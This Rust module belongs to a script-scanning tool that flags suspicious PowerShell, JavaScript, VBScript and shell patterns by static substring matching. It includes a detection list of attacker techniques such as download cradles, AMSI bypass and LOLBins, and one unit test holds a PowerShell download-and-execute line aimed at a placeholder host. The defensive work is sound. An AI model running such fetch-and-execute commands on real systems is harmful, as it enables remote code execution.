//! Script heuristics (PowerShell, JavaScript/WSH, VBScript, batch, shell). Static text matching only:
//! nothing is interpreted, decoded recursively or executed.
//!
//! Every rule is a deterministic, case-insensitive substring check. A hit is a heuristic signal with a
//! fixed severity. Evidence contains the rule pattern, never the surrounding file content.

use katia_core::result::{Indicator, RiskLevel};
use serde::{Deserialize, Serialize};

use crate::util::{evidence, heuristic};

/// Script family, inferred from the declared extension and content.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ScriptKind {
    PowerShell,
    JavaScript,
    VbScript,
    Batch,
    Shell,
    Python,
    Hta,
    Unknown,
}

impl ScriptKind {
    /// Infers the script family from a lowercase extension, falling back to the shebang line.
    pub fn from_extension_or_content(extension: Option<&str>, text: &str) -> Self {
        match extension.unwrap_or_default() {
            "ps1" | "psm1" => return Self::PowerShell,
            "js" | "jse" => return Self::JavaScript,
            "vbs" | "vbe" => return Self::VbScript,
            "bat" | "cmd" => return Self::Batch,
            "sh" => return Self::Shell,
            "py" => return Self::Python,
            "hta" => return Self::Hta,
            _ => {}
        }
        if text.starts_with("#!") {
            if text
                .lines()
                .next()
                .is_some_and(|line| line.contains("python"))
            {
                return Self::Python;
            }
            return Self::Shell;
        }
        Self::Unknown
    }
}

/// One matched rule. `count` is the number of occurrences of the pattern.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RuleHit {
    pub rule: String,
    pub pattern: String,
    pub severity: RiskLevel,
    pub count: u64,
}

/// Script heuristic report.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptReport {
    pub kind: ScriptKind,
    /// `utf-8`, `utf-16le` or `utf-16be` (lossy decoding when invalid).
    pub encoding: String,
    pub lines: u64,
    pub longest_line: u64,
    /// Longest run of base64-alphabet characters.
    pub longest_base64_run: u64,
    /// URLs with `http://` or `https://` scheme found in the text.
    pub url_count: u64,
    pub hits: Vec<RuleHit>,
}

/// Rule: id, pattern (lowercase), severity, title.
struct Rule {
    id: &'static str,
    pattern: &'static str,
    severity: RiskLevel,
    title: &'static str,
}

/// Lowercase substring rules. Each rule is a signal, not a verdict.
const RULES: &[Rule] = &[
    Rule {
        id: "ps_encoded_command",
        pattern: "-encodedcommand",
        severity: RiskLevel::High,
        title: "PowerShell con comando codificado en Base64",
    },
    Rule {
        id: "ps_encoded_command_short",
        pattern: " -enc ",
        severity: RiskLevel::High,
        title: "PowerShell con parámetro -enc",
    },
    Rule {
        id: "ps_download_cradle",
        pattern: "downloadstring(",
        severity: RiskLevel::High,
        title: "Descarga de contenido en memoria (DownloadString)",
    },
    Rule {
        id: "ps_download_file",
        pattern: "downloadfile(",
        severity: RiskLevel::High,
        title: "Descarga de archivo (DownloadFile)",
    },
    Rule {
        id: "ps_web_request",
        pattern: "invoke-webrequest",
        severity: RiskLevel::Medium,
        title: "Petición web desde PowerShell",
    },
    Rule {
        id: "ps_iex",
        pattern: "invoke-expression",
        severity: RiskLevel::High,
        title: "Evaluación dinámica de código (Invoke-Expression)",
    },
    Rule {
        id: "ps_iex_alias",
        pattern: "iex (",
        severity: RiskLevel::High,
        title: "Evaluación dinámica de código (alias iex)",
    },
    Rule {
        id: "ps_hidden_window",
        pattern: "-windowstyle hidden",
        severity: RiskLevel::Medium,
        title: "Ventana oculta",
    },
    Rule {
        id: "ps_execution_policy_bypass",
        pattern: "-executionpolicy bypass",
        severity: RiskLevel::Medium,
        title: "Omisión de la política de ejecución",
    },
    Rule {
        id: "ps_from_base64",
        pattern: "frombase64string",
        severity: RiskLevel::Medium,
        title: "Decodificación Base64 en tiempo de ejecución",
    },
    Rule {
        id: "ps_amsi_bypass",
        pattern: "amsiutils",
        severity: RiskLevel::High,
        title: "Referencia a AMSI (posible evasión del antivirus)",
    },
    Rule {
        id: "js_eval_decode",
        pattern: "eval(unescape(",
        severity: RiskLevel::High,
        title: "eval con decodificación de cadenas",
    },
    Rule {
        id: "js_eval_atob",
        pattern: "eval(atob(",
        severity: RiskLevel::High,
        title: "eval con decodificación Base64",
    },
    Rule {
        id: "js_from_char_code",
        pattern: "fromcharcode",
        severity: RiskLevel::Medium,
        title: "Construcción de cadenas con fromCharCode",
    },
    Rule {
        id: "wsh_shell",
        pattern: "wscript.shell",
        severity: RiskLevel::Medium,
        title: "Uso de WScript.Shell",
    },
    Rule {
        id: "wsh_shell_application",
        pattern: "shell.application",
        severity: RiskLevel::Medium,
        title: "Uso de Shell.Application",
    },
    Rule {
        id: "activex_object",
        pattern: "activexobject",
        severity: RiskLevel::Medium,
        title: "Creación de objetos ActiveX",
    },
    Rule {
        id: "adodb_stream",
        pattern: "adodb.stream",
        severity: RiskLevel::Medium,
        title: "Escritura de binarios con ADODB.Stream",
    },
    Rule {
        id: "xmlhttp_request",
        pattern: "msxml2.xmlhttp",
        severity: RiskLevel::Medium,
        title: "Petición HTTP mediante MSXML",
    },
    Rule {
        id: "certutil_decode",
        pattern: "certutil",
        severity: RiskLevel::High,
        title: "Uso de certutil (decodificación o descarga)",
    },
    Rule {
        id: "mshta_exec",
        pattern: "mshta",
        severity: RiskLevel::High,
        title: "Uso de mshta",
    },
    Rule {
        id: "regsvr32_scriptlet",
        pattern: "scrobj.dll",
        severity: RiskLevel::High,
        title: "regsvr32 con scriptlet remoto (Squiblydoo)",
    },
    Rule {
        id: "bitsadmin_transfer",
        pattern: "bitsadmin",
        severity: RiskLevel::High,
        title: "Transferencia con bitsadmin",
    },
    Rule {
        id: "rundll32_script",
        pattern: "javascript:",
        severity: RiskLevel::High,
        title: "Protocolo javascript: en contexto de ejecución",
    },
    Rule {
        id: "pipe_to_shell",
        pattern: "| sh",
        severity: RiskLevel::High,
        title: "Canalización hacia un intérprete de shell",
    },
    Rule {
        id: "base64_decode_cli",
        pattern: "base64 -d",
        severity: RiskLevel::Medium,
        title: "Decodificación Base64 por línea de comandos",
    },
];

/// Analyzes script text. `bytes` is the raw file content (UTF-8 or UTF-16 with BOM are decoded).
pub fn analyze_script(bytes: &[u8], extension: Option<&str>) -> ScriptReport {
    let (text, encoding) = decode(bytes);
    let lower = text.to_ascii_lowercase();
    let kind = ScriptKind::from_extension_or_content(extension, &text);

    let hits = RULES
        .iter()
        .filter_map(|rule| {
            let count = count_occurrences(&lower, rule.pattern);
            (count > 0).then(|| RuleHit {
                rule: rule.id.to_string(),
                pattern: rule.pattern.to_string(),
                severity: rule.severity,
                count,
            })
        })
        .collect();

    let mut lines = 0u64;
    let mut longest_line = 0u64;
    for line in text.lines() {
        lines += 1;
        longest_line = longest_line.max(line.chars().count() as u64);
    }

    ScriptReport {
        kind,
        encoding,
        lines,
        longest_line,
        longest_base64_run: longest_base64_run(&text),
        url_count: (count_occurrences(&lower, "http://") + count_occurrences(&lower, "https://")),
        hits,
    }
}

/// Indicators for a script report. Long Base64 blocks and very long lines are added as generic signals.
pub fn script_indicators(report: &ScriptReport) -> Vec<Indicator> {
    let mut out: Vec<Indicator> = report
        .hits
        .iter()
        .map(|hit| {
            let title = RULES
                .iter()
                .find(|rule| rule.id == hit.rule)
                .map_or("Patrón sospechoso", |rule| rule.title);
            heuristic(
                &format!("script_{}", hit.rule),
                title,
                format!(
                    "Patrón presente {} vez/veces. Señal heurística, no confirmada.",
                    hit.count
                ),
                hit.severity,
                vec![evidence(
                    "Patrón",
                    hit.pattern.clone(),
                    "local:script_rules",
                )],
            )
        })
        .collect();
    if report.longest_base64_run >= 300 {
        out.push(heuristic(
            "script_base64_blob",
            "Bloque Base64 largo",
            format!(
                "Hay una cadena Base64 de {} caracteres. Puede ser una carga codificada.",
                report.longest_base64_run
            ),
            RiskLevel::Medium,
            vec![evidence(
                "Longitud",
                report.longest_base64_run.to_string(),
                "local:script",
            )],
        ));
    }
    if report.longest_line >= 2000 {
        out.push(heuristic(
            "script_long_line",
            "Línea de código muy larga",
            format!(
                "La línea más larga tiene {} caracteres, habitual en código ofuscado.",
                report.longest_line
            ),
            RiskLevel::Low,
            vec![evidence(
                "Longitud de línea",
                report.longest_line.to_string(),
                "local:script",
            )],
        ));
    }
    out
}

fn decode(bytes: &[u8]) -> (String, String) {
    if let Some(body) = bytes.strip_prefix(&[0xFF, 0xFE]) {
        return (decode_utf16(body, false), "utf-16le".to_string());
    }
    if let Some(body) = bytes.strip_prefix(&[0xFE, 0xFF]) {
        return (decode_utf16(body, true), "utf-16be".to_string());
    }
    (
        String::from_utf8_lossy(bytes).into_owned(),
        "utf-8".to_string(),
    )
}

fn decode_utf16(bytes: &[u8], big_endian: bool) -> String {
    let units = bytes.as_chunks::<2>().0.iter().map(|pair| {
        if big_endian {
            u16::from_be_bytes(*pair)
        } else {
            u16::from_le_bytes(*pair)
        }
    });
    char::decode_utf16(units)
        .map(|result| result.unwrap_or(char::REPLACEMENT_CHARACTER))
        .collect()
}

fn count_occurrences(haystack: &str, needle: &str) -> u64 {
    if needle.is_empty() {
        return 0;
    }
    haystack.matches(needle).count() as u64
}

fn longest_base64_run(text: &str) -> u64 {
    let mut longest = 0u64;
    let mut current = 0u64;
    for ch in text.chars() {
        if ch.is_ascii_alphanumeric() || ch == '+' || ch == '/' || ch == '=' {
            current += 1;
            longest = longest.max(current);
        } else {
            current = 0;
        }
    }
    longest
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn powershell_download_cradle_is_heuristic_hit() {
        let script =
            b"$c = New-Object Net.WebClient; IEX ($c.DownloadString('http://x.example/a'))\r\n";
        let report = analyze_script(script, Some("ps1"));
        assert_eq!(report.kind, ScriptKind::PowerShell);
        let ids: Vec<String> = script_indicators(&report)
            .into_iter()
            .map(|i| i.id)
            .collect();
        assert!(ids.contains(&"script_ps_download_cradle".to_string()));
        assert!(ids.contains(&"script_ps_iex_alias".to_string()));
        assert_eq!(report.url_count, 1);
    }

    #[test]
    fn benign_text_has_no_hits() {
        let report = analyze_script(b"echo hello\n", Some("bat"));
        assert_eq!(report.kind, ScriptKind::Batch);
        assert!(report.hits.is_empty());
        assert!(script_indicators(&report).is_empty());
    }

    #[test]
    fn utf16_bom_is_decoded() {
        let mut data = vec![0xFF, 0xFE];
        for ch in "mshta http://x".encode_utf16() {
            data.extend_from_slice(&ch.to_le_bytes());
        }
        let report = analyze_script(&data, Some("txt"));
        assert_eq!(report.encoding, "utf-16le");
        assert!(report.hits.iter().any(|h| h.rule == "mshta_exec"));
    }

    #[test]
    fn long_base64_blob_is_reported() {
        let blob = "QUFB".repeat(100);
        let report = analyze_script(blob.as_bytes(), None);
        assert!(report.longest_base64_run >= 300);
        assert!(
            script_indicators(&report)
                .iter()
                .any(|i| i.id == "script_base64_blob")
        );
    }
}
